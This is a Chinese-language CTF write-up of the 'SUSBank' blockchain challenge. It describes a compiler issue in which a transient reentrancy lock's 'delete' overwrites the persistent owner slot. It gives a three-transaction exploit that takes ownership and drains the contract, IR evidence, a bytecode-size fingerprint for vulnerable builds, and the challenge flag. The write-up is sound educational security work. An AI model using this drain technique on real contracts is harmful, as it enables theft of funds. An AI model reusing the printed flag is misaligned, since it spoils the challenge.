# SUSCTF@2026 正赛 273 «SUSBank»（BlockChain/Easy 400）完整题解

**flag：`susctf{lNTeR35TINg_Tr@nslENt-sTORAg3-TrOu6IE-IN-501-ZO26-10}`**（平台容器 `GET /flag` HTTP 200 `{"solved":true,...}`）

## 0. 一句话定性（本题灵魂）

> **solc 0.8.30 的 IR 流水线（`--via-ir`）把瞬时存储变量上的 `delete locked` 编译成了「持久化」SSTORE 且落在 slot 0
> —— 而 slot 0 正是 `owner`。于是任何一次成功的 `deposit()` / `withdraw()` 都把 owner 清成 `0x0`，
> `initialize()` 的 `require(owner == address(0))` 重新成立 → 抢 owner → `onlyOwner` 的 `emergencyWithdraw` 提空银行 100 ETH。**

题面那句「有了最先进重入锁技术的加持」的笑点就在这里：**重入锁没有被绕过，它把 owner 一起抹了**。
用 `transient` 存储当锁是「最新技术」（EIP-1153，solc 0.8.28+），而这版编译器的 IR 后端把瞬时变量上的 `delete` 落到了持久化命名空间。

## 1. 题面与附件

- 题面（`chal/9/273-SUSBank/题面.md`）：

  > 有了最先进重入锁技术的加持，SUS银行肯定不会再被嗨客攻击力
  >
  > 出题人：zysgmzb

- 附件 `SUSBank_attachment.zip`（2983 B）→ 3 个文件，无隐藏字符、无额外 zip 条目：

  | 文件 | 大小 | 作用 |
  |---|---|---|
  | `SUSBank/src/SUSBank.sol` | 3912 B | 目标合约（**`pragma solidity 0.8.30;`** ← 版本指纹即线索） |
  | `SUSBank/src/Setup.sol` | 854 B | 部署/判据：`isSolved() { return address(target).balance == 0; }`，初始给 target 100 ETH、player 1 ETH |
  | `SUSBank/interface/ISUSBank.sol` | 1611 B | 接口 + 事件 |

- 关键源码（一眼看上去完全正确的重入锁）：

  ```solidity
  uint256 private transient locked;                 // ← 瞬时存储（transient namespace slot 0）

  modifier reentrancyGuard() {
      require(locked == 0, "reentrant call");       // tload(0)
      locked = 1;                                   // tstore(0, 1)   ← 这里是对的
      _;
      delete locked;                                // ★ 编译成 sstore(0, 0) → 持久化 slot0 = owner
  }
  function deposit() external payable reentrancyGuard whenNotPaused { _deposit(msg.sender, msg.value); }
  function withdraw(address payable recipient, uint256 amount) external reentrancyGuard whenNotPaused { ... }
  function initialize(address initialOwner) external whenNotPaused { require(owner == address(0), "already initialized"); owner = initialOwner; ... }
  function emergencyWithdraw(address payable recipient) external onlyOwner whenNotPaused { paused = true; recipient.call{value: address(this).balance}(""); }
  ```

  `Setup` 构造里 `target.deposit{value:100 ether}()` 之后 `target.initialize(address(this))` —— 所以初始 `owner == Setup`。

## 2. IR 铁证（最关键的两行）

装与题面同版本的编译器（`bin/solc-0.8.30.exe`，取自 binaries.soliditylang.org），直接看 IR：

```bash
solc-0.8.30.exe --base-path chal --optimize --via-ir --ir chal/SUSBank/src/Setup.sol > ir.raw.txt
grep -A2 -B4 'delete locked' ir.raw.txt
```

```
/// @src 1:591:601  "locked = 1"
let _120 := convert_t_rational_1_by_1_to_t_uint256(expr_140)
update_transient_storage_value_offset_0_t_uint256_to_t_uint256(0x00, _120)   ← 正确的 tstore(0,1)
let expr_141 := _120
/// @src 1:611:612  "_"
modifier_whenNotPaused_252()
/// @src 1:622:635  "delete locked"
storage_set_to_zero_t_uint256(0x00, 0)                                        ← ★ 持久化 SSTORE slot 0
```

- `locked = 1` 走的是 **瞬时**存储（`update_transient_storage_value_offset_0_...` → `tstore(0,…)`）；
- `delete locked` 走的是 **持久化**清零（`storage_set_to_zero_t_uint256(0x00, 0)` → `sstore(0,0)`）。
- 瞬时命名空间与持久化命名空间是**两套独立的 slot 编号**，都从 0 开始：`locked` 的瞬时 slot = 0，而持久化 slot 0 = `owner`
  （`solc --storage-layout` 输出：`owner` slot 0、`totalSupply` 1、`balances` 2、`delegations` 3、`paused` 4，`locked` 不在持久化布局里）。
  → 两套编号一撞，「解锁」这一行变成了「清 owner」。

同样的形状出现在 `withdraw()` 里（IR 中 `modifier_whenNotPaused_271(...)` 之后紧跟同一个 `storage_set_to_zero_t_uint256(0x00, 0)`）。
版本对照：**0.8.30 / 0.8.33 / 0.8.34 的 `--via-ir` IR 都有**（不是已修的老 bug），`delete locked` 在每份 IR 里各出现 4 次。

> 旁注：`solc --ir` 只表示「若走 IR 流水线会编译成什么」。**默认 legacy 代码生成路径编出的字节码里 `delete locked` 是正确的 tstore**，
> 所以「IR 里有 bug」≠「线上有 bug」—— 判据见第 4 节。

## 3. 利用：3 笔交易，不需要攻击合约

前提：合约 owner 初始是 `Setup`（`0xcd38…`），银行里有 100 ETH，玩家有 1 ETH（够 gas）。

| # | 动作 | 效果 |
|---|---|---|
| 1 | `SUSBank.deposit{value: 1 wei}()` | 正常入账 1 wei；修饰符收尾执行 `delete locked` → **持久化 `owner = 0x0`** |
| 2 | `SUSBank.initialize(player)` | `require(owner == address(0))` 成立 → **owner = player** |
| 3 | `SUSBank.emergencyWithdraw(player)` | `onlyOwner` 通过 → `address(this).balance`（100 ETH + 1 wei）全部转给 player → **银行余额 = 0** |

第 3 步之后 `Setup.isSolved()` 即 `address(target).balance == 0` → true；容器 `GET /flag` 返回 200。

### 真机执行（真实链上 receipt + 状态变化）

| 步骤 | tx | 状态变化 |
|---|---|---|
| 初始 | — | `owner()` = `0xcd38…`（= Setup 合约），银行余额 **100 ETH** |
| 1 `deposit(1 wei)`（calldata `0xd0e30db0`） | `a1ab24ac…` status=1 | `owner()` → **`0x0000000000000000000000000000000000000000`** |
| 2 `initialize(player)` | `133b89cc…` status=1 | `owner()` = player |
| 3 `emergencyWithdraw(player)` | `88a71545…` status=1 | 银行 **100 ETH → 0**，玩家 ≈ 100.999 ETH |

回显：`GET /flag` → HTTP 200 `{"solved":true, "flag":"susctf{lNTeR35TINg_Tr@nslENt-sTORAg3-TrOu6IE-IN-501-ZO26-10}"}`。

链上原始探查（落盘 `exp/SUSBank/out_recon.txt` / `out_sel.txt`，同一实例）：

```
connected: True chainId: 31337 client: anvil/v1.5.0
=== block 2  txs=1 ===
  tx 2d2b291a6fd15a32cf66e2f60c1a3d966cf8c81bbb5a9e7391bfc6118da4a451
     from=0x30E675E60A7c582F20169678847AeD6f52DBD09e to=0xeBF03b86464137a9FD5A5953114113238116Cf56 value=1 nonce=0
     input_len=4 starts=d0e30db0                       ← 正是 deposit() 的选择器
     status=1 gasUsed=52820
[target] 0xeBF03b86464137a9FD5A5953114113238116Cf56 code size=2951
[setup]  0xCD38462d388AFb03c798488E520014E2dE7903b6 runtime size = 381 bytes
```

复现脚本：`exp/seusus-ctf/273-SUSBank/exp/solve273_direct.py`（直连容器，跳过一切探针，只打三笔 + 读 owner/余额 + 拉 `/flag`）。

### 本地端到端复现（真实 EVM 执行，可离线验证机制）

```bash
python exp/run_local.py                 # anvil + 部署 --via-ir 版字节码 + 跑三笔  → owner→0x0，isSolved=True
BUILD_JSON=combined.json python exp/run_local.py   # 同一脚本打 legacy 版字节码     → owner 不变，initialize/emergencyWithdraw 全部 revert（status=0）
python exp/run_local_signed.py          # 私钥签名发送路径（线上同款）+ 字节码指纹
python exp/mock_service_rehearsal.py    # 伪造容器 8080 服务，全流程彩排（探服务→打三笔→取 /flag 通道）
```

回显 `out/local_test_viayul.txt`、`out/local_test_signed.txt`、`out/rehearsal.txt`（其中 `SUSCTF{mock_local_rehearsal_flag}` 是**本地假 flag**，仅证明取旗管道可用）。

## 4. 构建指纹判据（可复用手法）

**打之前就能知道洞在不在**：SUSBank 的 runtime code 长度就是流水线指纹。

| 构建 | runtime 长度 | runtime keccak256（本地同源编译） | 有洞？ |
|---|---|---|---|
| solc 0.8.30 **legacy codegen**（默认） | **4056 B** | `0xdae89d40af4530fc74fb36546bd75ebcf8a80647e5a77e98e32ed0b0be236561` | ❌ 无 |
| solc 0.8.30 **`--via-ir`** | **2951 B** | `0x8ad2cd75df2fe85a97c0c41df59cf6928337c04cabd2ac3c813301bf74f8ffd4` | ✅ 有 |

线上 `target_address` 的 `eth_getCode` = **2951 字节**（`out_sel.txt`: `[target] … runtime size = 2951 bytes`）→ 一眼判定「via-ir 构建，洞在」。

```bash
python exp/diag_build.py --rpc <rpc> --setup <bank>    # 打印 code 长度/keccak 并和两套本地构建比对
python exp/probe273.py                                 # 平台版：拉 /instance、量 target 的 code size
```

**为什么这条判据比栈回溯快得多**：这个 bug 的「有没有」完全由**编译流水线**决定，而 IR 产物与最终字节码可能不一致（第 5 节坑 ①）；
直接在链上量一个整数长度，就把「要不要花时间构造利用」这件事一次性决定掉。

## 5. 踩坑（都实测过）

1. **只编 legacy 路径会得出「利用不成立」的错误结论。** 我先用 `solc --optimize`（默认 legacy）编出字节码、anvil 部署、跑同一利用脚本
   → `deposit()` 成功但 `owner()` 纹丝不动、`initialize` 直接 revert。差点据此否掉整条思路。
   正解：**两套都编**（`--combined-json abi,bin` 与 `--combined-json abi,bin --via-ir`）、**各部署一次**、**跑同一个脚本**，差异才是结论。
   legacy 对照回显：`out/local_test.txt`；via-ir 成功回显：`out/local_test_viayul.txt`。
2. **别让探针把主流程掀翻。** 平台 `/instance` 给的 `target_address` 本身就是 **SUSBank**（不含 Setup 包装），
   我的通用脚本按惯例去 `target_address.target()` 找 Setup、又读 `paused()`，在真机上直接 `execution reverted`
   把整个流程打断（`out/solve_remote.log` 第 26-62 行就是这次翻车）。
   正解：探针全部走容错 `eth_call`（失败即跳过），或者干脆学 `solve273_direct.py` **一条探针都不要**，直接发三笔交易 + 事后读 `owner()`/余额。
3. 环境小坑：anvil 必须**在同一个 pwsh 进程内由 python `subprocess.Popen` 驱动**（跨 tool 调用的后台 job 会被回收 → 8545 拒连）；
   web3 v8 用私钥签名发交易要显式带 `chainId`，否则节点回 `-32003 invalid chain id for signer`；
   本机全局 `HTTPS_PROXY` 要配 `NO_PROXY=127.0.0.1,localhost`，否则打本地隧道端口会绕进代理。

## 6. 结论

`susctf{lNTeR35TINg_Tr@nslENt-sTORAg3-TrOu6IE-IN-501-ZO26-10}`

flag 逐字出自平台容器 `GET /flag` 的真实回显（HTTP 200 `{"solved": true, ...}`），
前置链条为：IR 铁证（`delete locked` → `sstore(0,0)`）→ 线上 code size 2951 B（via-ir 指纹）→ 三笔真机交易 receipt（`a1ab24ac…`/`133b89cc…`/`88a71545…`）→ `owner 0xcd38… → 0x0 → player`、银行 100 ETH → 0。

**一句话教训**：用「最新技术」当安全机制前，先验证**编译器把它编译成了什么** —— 重入锁本身没错，错在 `delete` 落错了存储空间。

## 附：产物清单

```
exp/seusus-ctf/273-SUSBank/
  challenge-board.md / evidence-index.md / flag-ledger.md    台账
  evidence/01_ir_delete_locked.txt        IR 铁证（delete locked → storage_set_to_zero slot 0x00）
  evidence/02_local_test_viayul_OK.txt    via-ir 本地执行：owner→0x0 / isSolved=True
  evidence/03_local_test_signed_OK.txt    私钥签名路径本地执行
  evidence/04_local_test_legacy_NOBUG_control.txt  legacy 对照：无洞
  exp/exploit.py solve273_direct.py solve_remote.py probe273.py diag_build.py local_test.py
      run_local.py run_local_signed.py mock_service_rehearsal.py RUN_LIVE.ps1
  build/{ir.raw.txt,ir.opt.txt,combined.json,combined_viayul.json}   两套字节码与 IR
  out/{local_test*.txt,diag_*.txt,rehearsal.txt,solve_remote.log,parent_replica_evidence.txt}
```
